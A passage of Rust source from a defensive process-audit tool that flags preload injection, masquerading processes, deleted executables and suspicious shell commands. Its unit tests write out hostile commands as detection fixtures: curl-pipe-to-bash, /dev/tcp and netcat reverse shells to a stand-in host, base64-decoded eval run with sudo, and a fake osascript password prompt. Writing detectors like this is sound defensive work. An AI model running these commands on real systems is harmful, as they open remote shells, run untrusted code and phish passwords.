            .is_ok_and(|p| p.to_string_lossy().ends_with(" (deleted)"));
    }
    exe.is_some_and(|e| e.is_absolute() && !e.exists())
}

/// Machine-wide injection settings.
fn system_flags() -> Vec<Flag> {
    let mut out = Vec::new();
    match std::env::consts::OS {
        "linux" => {
            if let Ok(text) = std::fs::read_to_string("/etc/ld.so.preload") {
                let libs: Vec<&str> = text
                    .lines()
                    .map(str::trim)
                    .filter(|l| !l.is_empty() && !l.starts_with('#'))
                    .collect();
                if !libs.is_empty() {
                    out.push(flag("ld-so-preload", Severity::High, format!("/etc/ld.so.preload loads {} into every program. Rootkits use this to hide files and processes", libs.join(", "))));
                }
            }
        }
        "macos" => {
            for var in ["DYLD_INSERT_LIBRARIES", "DYLD_LIBRARY_PATH"] {
                if let Some(v) = run_quiet("/bin/launchctl", &["getenv", var])
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty())
                {
                    out.push(flag(
                        "launchd-injection",
                        Severity::High,
                        format!("{var}={v} is set for every app you open (launchctl setenv)"),
                    ));
                }
            }
        }
        _ => {}
    }
    out
}

/// Runs the whole audit: a few seconds (two process samples, the probe and a re-check).
pub fn audit() -> ProcessAudit {
    let started = Instant::now();
    if !["macos", "linux", "windows"].contains(&std::env::consts::OS) {
        return ProcessAudit {
            supported: false,
            error: Some("Process audit isn't available on this platform".into()),
            ..Default::default()
        };
    }
    let kind = ProcessRefreshKind::new()
        .with_cpu()
        .with_exe(UpdateKind::Always)
        .with_cmd(UpdateKind::Always)
        .with_environ(UpdateKind::Always)
        .with_user(UpdateKind::Always);
    let mut sys = System::new();
    sys.refresh_processes_specifics(ProcessesToUpdate::All, true, kind);
    std::thread::sleep(sysinfo::MINIMUM_CPU_UPDATE_INTERVAL.max(Duration::from_millis(500)));
    sys.refresh_processes_specifics(ProcessesToUpdate::All, true, kind);

    let ctx = Ctx::current();
    let me = std::process::id();
    let infos: HashMap<u32, ProcInfo> = sys
        .processes()
        .values()
        .filter(|p| p.thread_kind().is_none() && p.status() != ProcessStatus::Zombie)
        .map(|p| {
            let pid = p.pid().as_u32();
            let injection_env = p
                .environ()
                .iter()
                .filter_map(|e| {
                    let e = e.to_string_lossy();
                    let (k, v) = e.split_once('=')?;
                    (k == "DYLD_INSERT_LIBRARIES" || k == "LD_PRELOAD")
                        .then(|| (k.to_string(), v.to_string()))
                })
                .filter(|(_, v)| !v.is_empty())
                .collect();
            let info = ProcInfo {
                pid,
                ppid: p.parent().map(Pid::as_u32),
                name: p.name().to_string_lossy().to_string(),
                exe: p.exe().map(|e| e.to_string_lossy().to_string()),
                exe_deleted: exe_deleted(pid, p.exe()),
                cmd: p
                    .cmd()
                    .iter()
                    .map(|a| a.to_string_lossy())
                    .collect::<Vec<_>>()
                    .join(" "),
                injection_env,
                uid: uid_of(p),
                cpu: p.cpu_usage(),
            };
            (pid, info)
        })
        .collect();

    let mut signatures: HashMap<String, SignatureInfo> = HashMap::new();
    let mut findings: Vec<ProcessFinding> = Vec::new();
    for info in infos.values() {
        if info.pid == me {
            continue;
        }
        let parent = info.ppid.and_then(|pp| infos.get(&pp));
        let flags = assess(info, parent, &ctx);
        if flags.is_empty() {
            continue;
        }
        let severity = flags
            .iter()
            .map(|f| f.severity.clone())
            .max_by_key(rank)
            .unwrap_or(Severity::Info);
        let signature = match (&info.exe, std::env::consts::OS) {
            (Some(exe), "macos") if severity != Severity::Info && !info.exe_deleted => Some(
                signatures
                    .entry(exe.clone())
                    .or_insert_with(|| crate::macos::code_signature(exe))
                    .clone(),
            ),
            _ => None,
        };
        let started_ms = sys
            .process(Pid::from_u32(info.pid))
            .map(|p| p.start_time() * 1000)
            .unwrap_or(0);
        findings.push(ProcessFinding {
            pid: info.pid,
            parent_pid: info.ppid,
            name: info.name.clone(),
            exe_path: info.exe.clone(),
            parent_name: parent.map(|p| p.name.clone()),
            command_line: info.cmd.chars().take(600).collect(),
            user_id: info.uid,
            cpu_percent: info.cpu,
            started_ms,
            signature,
            severity,
            flags,
        });
    }
    findings.sort_by(|a, b| {
        rank(&b.severity)
            .cmp(&rank(&a.severity))
            .then(b.flags.len().cmp(&a.flags.len()))
            .then(a.name.cmp(&b.name))
    });

    let sys_pids: HashSet<u32> = sys.processes().keys().map(|p| p.as_u32()).collect();
    let (views, hidden) = cross_view(&sys_pids);

    ProcessAudit {
        supported: true,
        scanned_at_ms: now_ms(),
        duration_ms: started.elapsed().as_millis() as u64,
        process_count: infos.len(),
        views,
        hidden,
        findings,
        system_flags: system_flags(),
        error: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mac() -> Ctx {
        Ctx {
            os: "macos",
            home: Some("/Users/bob".into()),
        }
    }
    fn p(name: &str, exe: &str) -> ProcInfo {
        ProcInfo {
            pid: 100,
            name: name.into(),
            exe: Some(exe.into()),
            ..Default::default()
        }
    }
    fn codes(f: &[Flag]) -> Vec<&'static str> {
        f.iter().map(|x| x.code).collect()
    }

    #[test]
    fn normal_apps_are_quiet() {
        let ctx = mac();
        for (n, e) in [
            ("Safari", "/Applications/Safari.app/Contents/MacOS/Safari"),
            ("launchd", "/sbin/launchd"),
            (
                "WindowServer",
                "/System/Library/PrivateFrameworks/SkyLight.framework/Resources/WindowServer",
            ),
            ("node", "/Users/bob/.nvm/versions/node/v22/bin/node"),
            ("code", "/Users/bob/.vscode/extensions/x/bin/code"),
            ("cargo", "/Users/bob/.cargo/bin/cargo"),
            ("python3", "/opt/homebrew/bin/python3"),
        ] {
            assert!(assess(&p(n, e), None, &ctx).is_empty(), "{n} flagged");
        }
    }

    #[test]
    fn temp_and_hidden_locations() {
        let ctx = mac();
        assert_eq!(
            codes(&assess(&p("x", "/tmp/x"), None, &ctx)),
            ["temp-folder"]
        );
        assert_eq!(
            codes(&assess(
                &p("x", "/private/var/folders/ab/cd/T/x"),
                None,
                &ctx
            )),
            ["temp-folder"]
        );
        assert_eq!(
            codes(&assess(&p("upd", "/Users/bob/.hidden/upd"), None, &ctx)),
            ["hidden-folder"]
        );
        assert_eq!(
            codes(&assess(&p(".x", "/Users/bob/Library/.x"), None, &ctx)),
            ["hidden-file"]
        );
        assert_eq!(
            codes(&assess(
                &p("setup", "/Users/bob/Downloads/setup"),
                None,
                &ctx
            )),
            ["downloads-folder"]
        );
    }

    #[test]
    fn masquerading_and_look_alikes() {
        let ctx = mac();
        assert_eq!(
            codes(&assess(
                &p("launchd", "/Users/bob/Library/launchd"),
                None,
                &ctx
            )),
            ["masquerading"]
        );
        assert_eq!(
            codes(&assess(&p("trustdd", "/Users/Shared/trustdd"), None, &ctx)),
            ["look-alike-name"]
        );
        let win = Ctx {
            os: "windows",
            home: Some("C:\\Users\\bob".into()),
        };
        assert!(assess(
            &p("svchost.exe", "C:\\Windows\\System32\\svchost.exe"),
            None,
            &win
        )
        .is_empty());
        assert!(codes(&assess(
            &p(
                "svchost.exe",
                "C:\\Users\\bob\\AppData\\Local\\Temp\\svchost.exe"
            ),
            None,
            &win
        ))
        .contains(&"masquerading"));
        assert!(codes(&assess(
            &p("svch0st.exe", "C:\\ProgramData\\svch0st.exe"),
            None,
            &win
        ))
        .contains(&"look-alike-name"));
    }

    #[test]
    fn deleted_executable_severity() {
        let ctx = mac();
        let mut built = p("backend", "/Users/bob/src/app/target/release/backend");
        built.exe_deleted = true;
        assert_eq!(assess(&built, None, &ctx)[0].severity, Severity::Medium);
        let mut tmp = p("x", "/tmp/x");
        tmp.exe_deleted = true;
        assert!(assess(&tmp, None, &ctx)
            .iter()
            .any(|f| f.code == "deleted-executable" && f.severity == Severity::High));
        let sim = "/Library/Developer/CoreSimulator/Volumes/iOS_22F77/Library/Developer/CoreSimulator/Profiles/Runtimes/iOS 18.5.simruntime/Contents/Resources/RuntimeRoot/usr/libexec/trustd";
        assert!(assess(&p("trustd", sim), None, &ctx).is_empty());
        let mut chrome = p(
            "Google Chrome Helper",
            "/Applications/Google Chrome.app/Contents/Frameworks/old/Helper",
        );
        chrome.exe_deleted = true;
        assert_eq!(assess(&chrome, None, &ctx)[0].severity, Severity::Info);
    }

    #[test]
    fn shell_from_browser_and_commands() {
        let ctx = mac();
        let parent = p(
            "Google Chrome",
            "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
        );
        let mut sh = p("bash", "/bin/bash");
        sh.cmd = "bash -c curl -s https://x.example/a.sh | bash".into();
        let c = codes(&assess(&sh, Some(&parent), &ctx));
        assert!(
            c.contains(&"shell-from-document-app") && c.contains(&"download-and-run"),
            "{c:?}"
        );

        let mut rev = p("bash", "/bin/bash");
        rev.cmd = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into();
        assert_eq!(codes(&assess(&rev, None, &ctx)), ["reverse-shell"]);

        // Decoding or fetching text to search it isn't running it.
        let mut search = p("zsh", "/bin/zsh");
        search.cmd = "/bin/zsh -c gh api repos/x/y/readme --jq .content | base64 -D | rg -n 'repo |--passive|shell|cargo (run|build)|docker exec'".into();
        assert!(codes(&assess(&search, None, &ctx)).is_empty(), "{:?}", codes(&assess(&search, None, &ctx)));
        let mut fetch = p("sh", "/bin/sh");
        fetch.cmd = "sh -c curl -s https://x.example/install.txt | grep -i shell".into();
        assert!(codes(&assess(&fetch, None, &ctx)).is_empty());
        // …but these run it.
        let mut dec = p("sh", "/bin/sh");
        dec.cmd = "sh -c echo aWQK | base64 -d | sudo bash".into();
        assert_eq!(codes(&assess(&dec, None, &ctx)), ["encoded-script"]);
        let mut sub = p("bash", "/bin/bash");
        sub.cmd = "bash -c \"$(curl -fsSL https://x.example/i.sh)\"".into();
        assert_eq!(codes(&assess(&sub, None, &ctx)), ["download-and-run"]);
        let mut ev = p("sh", "/bin/sh");
        ev.cmd = "sh -c eval $(echo ZWNobyBoaQ== | base64 --decode)".into();
        assert_eq!(codes(&assess(&ev, None, &ctx)), ["encoded-script"]);

        let mut nc = p("sh", "/bin/sh");
        nc.cmd = "sh -c nc -e /bin/sh 10.0.0.1 4444".into();
        assert_eq!(codes(&assess(&nc, None, &ctx)), ["reverse-shell"]);
        // "nc " inside other words ("inc and", "sync ") isn't netcat.
        let mut script = p("zsh", "/bin/zsh");
        script.cmd = "zsh -c python3 - <<EOF if inc and caught: sync -c x EOF".into();
        assert!(codes(&assess(&script, None, &ctx)).is_empty());

        let mut osa = p("osascript", "/usr/bin/osascript");
        osa.cmd = "osascript -e display dialog \"macOS needs your password\" default answer \"\" with hidden answer".into();
        assert_eq!(codes(&assess(&osa, None, &ctx)), ["password-prompt"]);

        let mut ok = p("zsh", "/bin/zsh");
        ok.cmd = "/bin/zsh -l".into();
        assert!(assess(
            &ok,
            Some(&p(
                "Terminal",
                "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal"
            )),
            &ctx
        )
        .is_empty());
    }

    #[test]
    fn injection_and_root() {
        let ctx = mac();
        let mut x = p("Slack", "/Applications/Slack.app/Contents/MacOS/Slack");
        x.injection_env = vec![(
            "DYLD_INSERT_LIBRARIES".into(),
            "/Users/Shared/spy.dylib".into(),
        )];
        assert_eq!(assess(&x, None, &ctx)[0].severity, Severity::High);
        let mut r = p("helper", "/Users/bob/bin/helper");
        r.uid = Some(0);
        assert_eq!(codes(&assess(&r, None, &ctx)), ["root-from-user-folder"]);
    }

    #[test]
    fn miners_and_kernel_thread_disguise() {
        let ctx = mac();
        assert!(codes(&assess(&p("xmrig", "/opt/x/xmrig"), None, &ctx)).contains(&"miner"));
        let linux = Ctx {
            os: "linux",
            home: Some("/home/bob".into()),
        };
        let mut k = p("kworker", "/var/lib/.k/kw");
        k.cmd = "[kworker/0:2]".into();
        assert!(codes(&assess(&k, None, &linux)).contains(&"fake-kernel-thread"));
    }

    #[test]
    fn edit_distance_works() {
        assert_eq!(edit_distance("svchost", "svch0st"), 1);
        assert_eq!(edit_distance("launchd", "launchd"), 0);
        assert_eq!(edit_distance("lsass", "lsasss"), 1);
    }

    /// Runs the real audit on this machine: nothing should be hidden, and it should finish in seconds.
    #[test]
    fn live_audit() {
        let a = audit();
        assert!(a.supported);
        eprintln!(
            "{} processes in {} ms; views: {:?}",
            a.process_count,
            a.duration_ms,
            a.views
                .iter()
                .map(|v| (v.name.as_str(), v.count))
                .collect::<Vec<_>>()
        );
        for h in &a.hidden {
            eprintln!("HIDDEN {:?}", h);
        }
        for f in &a.findings {
            eprintln!(
                "{:?} {} {} {:?} {:?}",
                f.severity,
                f.pid,
                f.name,
                f.exe_path,
                f.flags.iter().map(|x| x.code).collect::<Vec<_>>()
            );
        }
        for s in &a.system_flags {
            eprintln!("SYSTEM {:?}", s);
        }
        assert!(a.process_count > 10);
    }
}
